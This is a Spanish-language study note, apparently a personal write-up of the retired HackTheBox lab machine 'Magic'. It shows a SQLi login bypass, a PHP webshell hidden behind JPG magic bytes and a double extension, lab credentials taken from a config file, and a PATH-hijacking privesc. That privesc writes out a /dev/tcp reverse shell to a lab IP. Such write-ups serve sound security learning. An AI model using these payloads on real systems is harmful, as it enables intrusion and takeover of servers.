---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Magic"
formato: máquina
leido: 
aliases:
  - HTB Magic
  - Magic
tags:
  - dominio/web
  - plataforma/linux
---

# @htb-magic

## De qué va

Máquina **Magic** de HackTheBox (Linux, Media, retirada). Cadena **web → root**: **SQLi** de bypass de login, **file upload** con doble extensión + magic bytes para webshell, credenciales en un config, y el privesc es un **PATH hijacking** sobre un binario SUID.

## Cadena en una línea

`nmap` (22, 80) → login con **SQLi** `' or 1=1-- -` → `upload.php` → webshell `webshell.php.jpg` (**doble extensión** + **magic bytes** JPG) en `/images/uploads` → RCE como `www-data` → `db.php5` con `theseus:iamkingtheseus` (MySQL no expuesto) → **chisel** (o `mysqldump`) para leer la tabla `login` → pass de `theseus` `Th3s3usW4sK1ng` → `su theseus` → SUID `/bin/sysinfo` llama comandos sin ruta absoluta → **PATH hijacking** → root.

## Foothold — SQLi + file upload

> **Técnica:** [[MOC - SQL injection]] · [[SQLi contextos - matriz de referencia]] · [[File upload - bypass de validación]] · [[File upload bypass - matriz de referencia]] · [[Webshell]]
>
> 1. El login cae a **SQLi** de bypass: `' or 1=1-- -` en el usuario → entro a `upload.php`.
> 2. El upload valida extensión (`.jpg/.png`) **y** contenido (magic bytes). Lo sorteo con **doble extensión** + cabecera JPG:
>    ```bash
>    echo 'FFD8FFDB' | xxd -r -p > webshell.php.jpg
>    echo '<?=`$_GET[0]`?>' >> webshell.php.jpg
>    ```
> 3. El archivo cae en `/images/uploads/` → `curl ".../webshell.php.jpg?0=id"` → RCE como `www-data`. Reverse shell + PTY.

^foothold

## Lateral — creds en config → MySQL

> **Técnica:** [[Búsqueda de credenciales en Linux - matriz de referencia]] · [[MySQL - matriz de referencia]]
>
> 1. `/var/www/Magic/db.php5` → `theseus:iamkingtheseus` (MySQL local, sin cliente `mysql` en la víctima).
> 2. **Opción A:** túnel **chisel** reverso del 3306 → `mysql -h 127.0.0.1 -u theseus -p...`. **Opción B (más simple):** `mysqldump -u theseus -p Magic` directo en la víctima.
> 3. La tabla `login` tiene la pass en claro de `theseus`: `Th3s3usW4sK1ng` → `su theseus`; `user.txt`.

^lateral

## Root — PATH hijacking sobre SUID

> **Técnica:** [[PATH hijacking]] · [[Enumeración de privesc Linux - matriz de referencia]]
>
> 1. `find / -perm -4000 -type f` → `/bin/sysinfo` (SUID root). `strings` muestra que llama `cat`, `free`, `lshw`, `fdisk` **sin ruta absoluta**.
> 2. Planto un `cat` malicioso primero en el `$PATH`:
>    ```bash
>    export PATH=/tmp:$PATH
>    echo "/bin/bash -c '/bin/bash -i >& /dev/tcp/10.10.14.x/5555 0>&1'" > /tmp/cat
>    chmod +x /tmp/cat
>    /bin/sysinfo
>    ```
> 3. **Confirma:** `sysinfo` (SUID root) ejecuta mi `cat` → shell de root; `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[MOC - SQL injection]] · [[File upload - bypass de validación]] · [[PATH hijacking]] · [[Enumeración de privesc Linux - matriz de referencia]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-magic`)
- [ ] Candidato a zettel: **PATH hijacking** sobre binario SUID que llama comandos por nombre relativo (recurre con `[[@htb-busqueda]]`, `[[@htb-oopsie]]`). Enlace naranja arriba.
- [ ] Candidato a fila de matriz (`[[File upload bypass - matriz de referencia]]`): **doble extensión + magic bytes** como combinación cuando hay dos validaciones.

## Notas

El foothold combina dos bypasses de upload a la vez (extensión por doble `.php.jpg` + contenido por cabecera `FFD8FFDB`). El privesc es el **PATH hijacking de libro**: un SUID que confía en `$PATH` ejecuta cualquier homónimo que yo ponga primero.
